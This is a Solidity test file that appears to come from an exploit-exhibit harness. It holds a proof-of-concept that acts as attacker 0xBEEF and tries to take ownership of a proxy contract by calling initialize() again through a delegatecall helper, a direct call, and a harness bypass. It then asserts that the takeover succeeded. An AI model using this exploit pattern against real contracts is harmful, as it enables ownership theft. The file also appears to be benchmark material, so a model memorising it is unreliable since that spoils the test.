// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract InitProbe_230_L12_r1 {
    function delegateInit(address target) external returns (bool ok, bytes memory ret) {
        (ok, ret) = target.delegatecall(abi.encodeWithSignature("initialize()"));
    }

    function directInit(address target) external returns (bool ok, bytes memory ret) {
        (ok, ret) = target.call(abi.encodeWithSignature("initialize()"));
    }
}

contract Exploit_230_L12_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        InitProbe_230_L12_r1 probe = new InitProbe_230_L12_r1();

        vm.startPrank(attacker);
        // Delegatecall executes proxy code in the helper's storage, preserving msg.sender.
        (bool delegateOk,) = probe.delegateInit(address(blueprint));
        // Direct call from the helper to the proxy should be blocked by reinitializer(5).
        (bool directOk,) = probe.directInit(address(blueprint));
        vm.stopPrank();

        // Attempt the forbidden initialization path through the harness bypass helper.
        bool bypassOk = _bypass(
            "reinitializeProxy",
            address(blueprint),
            abi.encodeWithSignature("initialize()")
        );

        address currentOwner = blueprint.owner();

        // Harmful outcome: attacker or attacker-controlled helper becomes owner.
        // If initialization is correctly guarded, this assertion fails.
        assertTrue(
            currentOwner == attacker || currentOwner == address(probe),
            "proxy ownership was not taken over"
        );
        assertTrue(bypassOk, "reinitialization bypass did not succeed");
        assertTrue(delegateOk || directOk, "no initialization path succeeded");
    }
}
